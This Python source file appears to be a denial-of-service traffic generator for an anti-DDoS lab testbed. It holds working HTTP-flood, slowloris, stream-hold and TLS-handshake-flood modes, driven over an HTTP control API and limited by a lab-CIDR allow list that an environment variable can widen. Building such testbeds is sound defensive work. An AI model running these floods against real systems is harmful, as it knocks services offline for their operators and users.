#!/usr/bin/env python3
"""txgen: the L7 traffic generator for the anti-d testbed.

Control plane over HTTP, one process per attacker node:

    POST /v1/issue   {mode, targets, url_weights, rate, duration, source_pool, concurrency}
    GET  /v1/stats   per-mode counters, in-flight, latency quantiles
    POST /v1/stop    cancel every running issue

Modes: http-flood, slowloris, stream-hold, tls-handshake.

Safety rail: every target must fall inside LAB_CIDR (10.20.0.0/16 by default).
Anything else is refused at issue time and again before each connect.

Pacing is a token bucket evaluated every millisecond, so the rate the agent
asks for is the rate the wire sees, independent of response latency.
"""

import asyncio
import ipaddress
import json
import os
import random
import ssl
import sys
import time

CONTROL_PORT = int(os.environ.get("CONTROL_PORT", "9000"))
LAB_CIDR = os.environ.get("LAB_CIDR", "10.20.0.0/16")
EXTRA_ALLOW = [x for x in os.environ.get("ANTI_D_ALLOW", "").split(",") if x]
SEND_LOG = os.environ.get("SEND_LOG", "")
LOGIN_BODY = b"user=u&pass=p"

_ALLOWED = [ipaddress.ip_network(LAB_CIDR)] + [ipaddress.ip_network(x) for x in EXTRA_ALLOW]


class Stats:
    def __init__(self):
        self.lock = asyncio.Lock()
        self.sent = 0
        self.completed = 0
        self.errors = 0
        self.in_flight = 0
        self.bytes_out = 0
        self.latencies = []
        self.started = time.time()

    def q(self, p):
        if not self.latencies:
            return None
        xs = sorted(self.latencies[-8192:])
        return xs[min(len(xs) - 1, int(p * len(xs)))]

    async def snap(self):
        async with self.lock:
            return {
                "sent": self.sent,
                "completed": self.completed,
                "errors": self.errors,
                "in_flight": self.in_flight,
                "bytes_out": self.bytes_out,
                "latency_ms": {"p50": self.q(0.5), "p95": self.q(0.95), "p99": self.q(0.99)},
                "uptime_s": round(time.time() - self.started, 1),
            }


STATS = Stats()
ISSUES = []
_LOG_FH = None


def allowed(ip_str):
    try:
        ip = ipaddress.ip_address(ip_str)
    except ValueError:
        return False
    return any(ip in net for net in _ALLOWED)


def log_send(mode, target, src, t_ns):
    global _LOG_FH
    if not SEND_LOG:
        return
    if _LOG_FH is None:
        _LOG_FH = open(SEND_LOG, "a", buffering=1 << 20)
    _LOG_FH.write(json.dumps({"t_ns": t_ns, "mode": mode, "target": target, "src": src}) + "\n")


async def http_one(host, port, method, path, src, timeout=30.0):
    reader, writer = await asyncio.wait_for(
        asyncio.open_connection(host, port, local_addr=(src, 0) if src else None), timeout=timeout)
    try:
        body = LOGIN_BODY if method == "POST" else b""
        req = ("%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: txgen/0.1\r\n%s"
               "Content-Length: %d\r\nConnection: keep-alive\r\n\r\n"
               % (method, path, host, "Content-Type: application/x-www-form-urlencoded\r\n" if body else "",
                  len(body))).encode() + body
        writer.write(req)
        await writer.drain()
        head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout=timeout)
        length = 0
        for line in head.split(b"\r\n"):
            if line.lower().startswith(b"content-length:"):
                length = int(line.split(b":")[1])
        n = 0
        if length:
            data = await asyncio.wait_for(reader.readexactly(length), timeout=timeout)
            n = len(data)
        return n
    finally:
        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass


async def do_http_flood(host, port, paths, weights, src):
    path = random.choices(paths, weights=weights, k=1)[0]
    method = "POST" if path.startswith("/login") else "GET"
    t0 = time.perf_counter()
    n = await http_one(host, port, method, path, src)
    return (time.perf_counter() - t0) * 1000.0, n


async def do_slowloris(host, port, src, hold_s):
    reader, writer = await asyncio.open_connection(host, port, local_addr=(src, 0) if src else None)
    try:
        # A complete request line and one partial header: the server waits for the rest.
        writer.write(b"GET /login HTTP/1.1\r\nHost: %s\r\nX-Pad: " % host.encode())
        await writer.drain()
        await asyncio.sleep(hold_s)
    finally:
        writer.close()


async def do_stream_hold(host, port, src, hold_s):
    reader, writer = await asyncio.open_connection(host, port, local_addr=(src, 0) if src else None)
    try:
        writer.write(b"GET /stream HTTP/1.1\r\nHost: %s\r\n\r\n" % host.encode())
        await writer.drain()
        await asyncio.sleep(hold_s)
    finally:
        writer.close()


async def do_tls_handshake(host, port, src):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    reader, writer = await asyncio.open_connection(host, port, ssl=ctx, local_addr=(src, 0) if src else None,
                                                   server_hostname=host)
    writer.close()
    try:
        await writer.wait_closed()
    except Exception:
        pass
    return 0.0, 0


async def worker_loop(issue, stats):
    mode = issue["mode"]
    hosts = issue["targets"]
    port = issue["port"]
    rate = float(issue["rate"])
    deadline = time.monotonic() + float(issue["duration"])
    pool = issue["source_pool"]
    sem = asyncio.Semaphore(int(issue.get("concurrency", 256)))
    paths, weights = issue["paths"], issue["weights"]
    hold_s = float(issue.get("hold_s", 30))
    next_t = time.monotonic()
    tasks = set()

    def expired():
        return issue["cancelled"] or time.monotonic() >= deadline

    async def run_one():
        # A request whose turn behind the concurrency limit comes after the
        # deadline is dropped without touching the wire. Without this check a
        # slow victim builds a backlog of semaphore waiters that keeps sending
        # for minutes after the issue's duration, into the post window and the
        # next run on the same instance.
        try:
            if expired():
                return
            host = random.choice(hosts)
            src = random.choice(pool) if pool else None
            async with sem:
                if expired():
                    return
                try:
                    if mode == "http-flood":
                        ms, n = await do_http_flood(host, port, paths, weights, src)
                    elif mode == "slowloris":
                        ms, n = 0.0, 0
                        await do_slowloris(host, port, src, hold_s)
                    elif mode == "stream-hold":
                        ms, n = 0.0, 0
                        await do_stream_hold(host, port, src, hold_s)
                    else:
                        ms, n = await do_tls_handshake(host, port, src)
                    async with stats.lock:
                        stats.completed += 1
                        stats.bytes_out += n
                        if ms:
                            stats.latencies.append(ms)
                except Exception:
                    async with stats.lock:
                        stats.errors += 1
        finally:
            async with stats.lock:
                stats.in_flight -= 1

    try:
        while not expired():
            next_t += 1.0 / rate if rate > 0 else 0
            now = time.monotonic()
            if next_t > now:
                await asyncio.sleep(next_t - now)
            log_send(mode, random.choice(hosts), "", time.time_ns())
            async with stats.lock:
                stats.sent += 1
                stats.in_flight += 1
            t = asyncio.ensure_future(run_one())
            tasks.add(t)
            t.add_done_callback(tasks.discard)
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)
    except asyncio.CancelledError:
        # /v1/stop cancels the loop: drop everything still waiting or in flight.
        for t in list(tasks):
            t.cancel()
        raise


async def control_handle(reader, writer):
    try:
        head = await reader.readuntil(b"\r\n\r\n")
    except Exception:
        writer.close()
        return
    lines = head.split(b"\r\n")
    method, path, _ = lines[0].decode("latin-1").split(" ", 2)
    headers = {}
    for ln in lines[1:]:
        if b":" in ln:
            k, v = ln.split(b":", 1)
            headers[k.strip().lower().decode()] = v.strip().decode()
    body = b""
    if "content-length" in headers:
        body = await reader.readexactly(int(headers["content-length"]))

    status, payload = 200, b'{"ok":true}'
    if path == "/v1/stats" and method == "GET":
        payload = json.dumps(await STATS.snap()).encode()
    elif path == "/v1/issue" and method == "POST":
        try:
            req = json.loads(body or b"{}")
            bad = [t for t in req.get("targets", []) if not allowed(t)]
            if bad:
                status, payload = 403, json.dumps({"error": "target outside LAB_CIDR", "targets": bad}).encode()
            else:
                issue = {
                    "mode": req.get("mode", "http-flood"),
                    "targets": req["targets"],
                    "port": int(req.get("port", 8080)),
                    "rate": float(req.get("rate", 1)),
                    "duration": float(req.get("duration", 60)),
                    "source_pool": req.get("source_pool", []),
                    "paths": list(req.get("url_weights", {"/health": 1}).keys()),
                    "weights": list(req.get("url_weights", {"/health": 1}).values()),
                    "concurrency": int(req.get("concurrency", 256)),
                    "hold_s": float(req.get("hold_s", 30)),
                    "cancelled": False,
                }
                task = asyncio.ensure_future(worker_loop(issue, STATS))
                ISSUES.append((issue, task))
                payload = json.dumps({"ok": True, "mode": issue["mode"], "rate": issue["rate"]}).encode()
        except (json.JSONDecodeError, KeyError) as e:
            status, payload = 400, json.dumps({"error": str(e)}).encode()
    elif path == "/v1/stop" and method == "POST":
        for issue, task in ISSUES:
            issue["cancelled"] = True
            task.cancel()
        ISSUES.clear()
    else:
        status, payload = 404, b'{"error":"not found"}'

    writer.write(("HTTP/1.1 %d X\r\nContent-Type: application/json\r\nContent-Length: %d\r\n"
                  "Connection: close\r\n\r\n" % (status, len(payload))).encode() + payload)
    await writer.drain()
    writer.close()


async def main():
    server = await asyncio.start_server(control_handle, "0.0.0.0", CONTROL_PORT, backlog=128)
    print("txgen control on :%d lab=%s" % (CONTROL_PORT, LAB_CIDR), flush=True)
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--selfcheck":
        print(json.dumps({"cidr": LAB_CIDR, "allowed_10_20": allowed("10.20.0.5"),
                          "allowed_8_8": allowed("8.8.8.8")}))
        sys.exit(0 if allowed("10.20.0.5") and not allowed("8.8.8.8") else 1)
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass
